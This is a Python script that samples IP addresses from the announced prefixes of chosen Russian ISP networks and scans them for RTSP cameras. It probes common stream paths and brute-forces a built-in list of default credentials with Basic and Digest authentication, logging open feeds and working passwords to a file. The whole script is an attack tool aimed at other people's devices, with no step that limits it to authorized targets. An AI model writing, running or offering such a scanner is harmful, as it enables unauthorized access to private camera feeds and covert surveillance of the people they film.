#!/usr/bin/env python3
"""Find exposed RTSP cameras in Russian ISP ranges.

Samples IPs from announced prefixes of the given ASNs (RIPE Stat),
probes RTSP, reports open / default-credential cameras.
"""
import argparse
import asyncio
import base64
import collections
import hashlib
import ipaddress
import json
import random
import re
import sys
import urllib.request

RIPE = "https://stat.ripe.net/data/announced-prefixes/data.json?resource=AS{}"
UA = "LibVLC/3.0.20 (LIVE555 Streaming Media v2022.12.07)"
DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "12345"), ("admin", ""), ("admin", "password"),
    ("admin", "Admin123"), ("root", "pass"), ("root", "root"), ("admin", "123456"),
    ("admin", "888888"), ("admin", "admin123"), ("user", "user"), ("admin", "1111"),
    ("admin", "666666"), ("admin", "9999"), ("admin", "1234"), ("admin", "12345678"),
    ("admin", "abc123"), ("admin", "abcd1234"), ("admin", "Admin12345"), ("888888", "888888"),
    ("admin", "12345admin"), ("admin", "cam"), ("admin", "camera"), ("admin", "111111"),
]
DESCRIBE_PATHS = ["/", "/Streaming/Channels/101", "/cam/realmonitor?channel=1&subtype=0",
                  "/onvif-http/snapshot?Profile_1", "/h264/ch1/main/av_stream",
                  "/live/ch0", "/11", "/Streaming/Channels/1", "/video1", "/12",
                  "/1/1", "/h264", "/stream1", "/av0_0", "/media/video1"]
STATS = collections.Counter()


def prefixes(asns):
    out = []
    for asn in asns:
        with urllib.request.urlopen(RIPE.format(asn), timeout=30) as r:
            data = json.load(r)
        out += [p["prefix"] for p in data["data"]["prefixes"]]
    return out


def sample(prefs, n):
    nets = [ipaddress.ip_network(p) for p in prefs]
    nets = [n_ for n_ in nets if n_.version == 4 and n_.num_addresses >= 64]
    got, seen = [], set()
    while len(got) < n and len(seen) < n * 50:
        net = random.choice(nets)
        ip = str(net.network_address + random.randrange(1, net.num_addresses - 1))
        if ip in seen:
            continue
        seen.add(ip)
        got.append(ip)
    return got


async def rtsp(ip, port, timeout, path="/", creds=None, challenge=None):
    """Send DESCRIBE and return (ip, port, code, status_line, sdp)."""
    uri = f"rtsp://{ip}:{port}{path}"
    auth = ""
    if creds:
        if challenge and "digest" in challenge.lower():
            auth = "Authorization: " + digest(creds, "DESCRIBE", uri, challenge) + "\r\n"
        else:
            token = base64.b64encode(f"{creds[0]}:{creds[1]}".encode()).decode()
            auth = f"Authorization: Basic {token}\r\n"
    req = (f"DESCRIBE {uri} RTSP/1.0\r\nCSeq: 1\r\n"
           f"User-Agent: {UA}\r\nAccept: application/sdp\r\n{auth}\r\n")
    try:
        r, w = await asyncio.wait_for(asyncio.open_connection(ip, port), timeout)
        w.write(req.encode())
        await w.drain()
        head = (await asyncio.wait_for(r.read(2048), timeout)).decode("utf-8", "replace")
        w.close()
    except Exception as e:
        STATS[type(e).__name__] += 1
        return None
    first = head.split("\r\n", 1)[0]
    m = re.match(r"RTSP/1\.0 (\d{3})", first)
    if not m:
        STATS["not-rtsp"] += 1
        return None
    STATS["rtsp"] += 1
    return ip, port, int(m.group(1)), first, head


def digest(creds, method, uri, challenge):
    def md5(s):
        return hashlib.md5(s.encode()).hexdigest()
    realm = re.search(r'realm="([^"]*)"', challenge, re.I)
    nonce = re.search(r'nonce="([^"]*)"', challenge, re.I)
    if not (realm and nonce):
        return ""
    realm, nonce = realm.group(1), nonce.group(1)
    qop = re.search(r'qop="?([^",]*)"?', challenge, re.I)
    ha1 = md5(f"{creds[0]}:{realm}:{creds[1]}")
    ha2 = md5(f"{method}:{uri}")
    fields = (f'username="{creds[0]}", realm="{realm}", nonce="{nonce}", uri="{uri}"')
    if qop:
        cnonce, nc = "3f1c0d9e", "00000001"
        resp = md5(f"{ha1}:{nonce}:{nc}:{cnonce}:auth:{ha2}")
        fields += f', qop=auth, nc={nc}, cnonce="{cnonce}"'
    else:
        resp = md5(f"{ha1}:{nonce}:{ha2}")
    return f"Digest {fields}, response=\"{resp}\""


async def probe(ip, sem, timeout):
    async with sem:
        first = await rtsp(ip, 554, timeout)
        if not first:
            return None
        last = first
        for path in DESCRIBE_PATHS:
            res = first if path == "/" else await rtsp(ip, 554, timeout, path)
            if not res:
                continue
            if res[2] == 200:
                return res
            last = res
            if res[2] == 401:
                challenge = res[4]
                for c in DEFAULT_CREDS:
                    r2 = await rtsp(ip, 554, timeout, path, creds=c, challenge=challenge)
                    if r2 and r2[2] == 200:
                        return r2 + (c,)
                    if r2 and r2[2] == 401:
                        challenge = r2[4]
        return last


async def spawn(ips, concurrency, timeout, outfile):
    sem = asyncio.Semaphore(concurrency)
    done = 0
    tasks = [asyncio.create_task(probe(ip, sem, timeout)) for ip in ips]
    for t in asyncio.as_completed(tasks):
        done += 1
        res = await t
        if res:
            ip, port, code, line, sdp = res[:5]
            creds = res[5] if len(res) > 5 else None
            if code == 200:
                tag = "OPEN-DEFAULT-CREDS" if creds else "OPEN"
            else:
                tag = f"AUTH-{code}"
            server = dict(
                (k.lower(), v.strip()) for k, v in
                re.findall(r"^([\w-]+):\s*(.+)$", sdp, re.M)
                if k.lower() in ("server", "www-authenticate"))
            print(f"[{done}/{len(ips)}] {tag} {ip}:{port} "
                  f"{'%s:%s' % creds if creds else ''} {server}", flush=True)
            with open(outfile, "a") as f:
                f.write(json.dumps({"ip": ip, "port": port, "code": code,
                                    "creds": creds, "sdp": sdp,
                                    "server": server}) + "\n")
        if done % 500 == 0:
            print(f"... {done}/{len(ips)} scanned", flush=True)


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--asns", required=True)
    p.add_argument("--count", type=int, default=2000)
    p.add_argument("--concurrency", type=int, default=800)
    p.add_argument("--timeout", type=float, default=4.0)
    p.add_argument("--seed", type=int, default=None)
    p.add_argument("--out", default="hits.jsonl")
    a = p.parse_args()
    if a.seed is not None:
        random.seed(a.seed)
    asns = [x.strip() for x in a.asns.split(",")]
    prefs = prefixes(asns)
    ips = sample(prefs, a.count)
    print(f"{len(prefs)} prefixes from {asns}, sampling {len(ips)} ips", flush=True)
    asyncio.run(spawn(ips, a.concurrency, a.timeout, a.out))
    print("stats:", dict(STATS.most_common(8)), flush=True)


if __name__ == "__main__":
    sys.exit(main())
